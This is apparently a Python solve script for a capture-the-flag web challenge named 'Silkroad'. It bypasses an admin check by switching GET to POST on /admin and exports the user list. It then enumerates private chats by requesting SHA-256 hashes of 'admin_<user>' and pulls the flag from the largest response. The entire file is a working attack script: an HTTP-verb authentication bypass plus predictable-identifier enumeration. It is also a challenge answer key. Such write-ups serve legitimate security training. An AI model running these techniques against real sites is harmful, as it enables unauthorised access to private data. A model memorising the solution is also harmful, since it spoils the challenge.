#!/usr/bin/env python3
"""Silkroad — enumerate admin chats by hashing admin_<user>.

Flow:
  1. POST /admin            -> admin panel (missing auth on POST)
  2. POST /admin/export     -> users.txt
  3. For each user, GET /chat/sha256("admin_<user>")
  4. The flag chat is ~3-4x larger than the decoys -> extract flag

usage: python3 solve.py https://<instance-host>
"""
import hashlib
import re
import sys

import requests

base = sys.argv[1].rstrip("/")
s = requests.Session()

# 1. Confirm GET /admin is 403 (the "before" state)
r = s.get(f"{base}/admin")
assert r.status_code == 403, f"GET /admin expected 403, got {r.status_code}"

# 2. Flip to POST -> admin panel
r = s.post(f"{base}/admin")
assert r.status_code == 200, f"POST /admin expected 200, got {r.status_code}"
print("[+] admin panel unlocked via POST")

# 3. Download users.txt
r = s.post(f"{base}/admin/export")
users = [u.strip() for u in r.text.strip().split("\n") if u.strip()]
print(f"[+] got {len(users)} usernames")

# 4. Hash and probe each admin_<user> chat
best = (0, None)
for u in users:
    h = hashlib.sha256(f"admin_{u}".encode()).hexdigest()
    r = s.get(f"{base}/chat/{h}")
    if r.status_code == 200:
        size = len(r.text)
        if size > best[0]:
            best = (size, r.text)
        print(f"    {u:22s} -> {h[:12]}...  {size:5d} bytes")

# 5. The outlier is the flag chat
if not best[1]:
    sys.exit("[-] no chats found")
flag = re.search(r"Securinets\{[^}]+\}", best[1])
if not flag:
    sys.exit("[-] biggest chat has no flag")
print(f"\n[+] flag: {flag.group(0)}")
